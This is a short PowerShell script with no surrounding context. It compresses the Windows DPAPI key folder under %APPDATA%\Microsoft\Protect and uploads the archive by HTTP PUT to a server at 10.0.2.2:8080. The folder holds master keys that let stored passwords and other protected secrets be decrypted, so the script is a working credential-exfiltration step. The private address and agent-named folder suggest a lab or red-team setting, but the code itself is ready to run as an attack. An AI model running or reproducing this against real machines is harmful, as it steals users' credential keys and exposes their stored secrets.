$src="$env:APPDATA\Microsoft\Protect"
Compress-Archive -Path $src -DestinationPath "C:\Users\alt\EXP\agent\protect.zip" -Force
try { (Invoke-WebRequest -Uri "http://10.0.2.2:8080/put/protect.zip" -Method Put -InFile "C:\Users\alt\EXP\agent\protect.zip" -UseBasicParsing -TimeoutSec 60).StatusCode } catch { "ERR "+$_.Exception.Message }
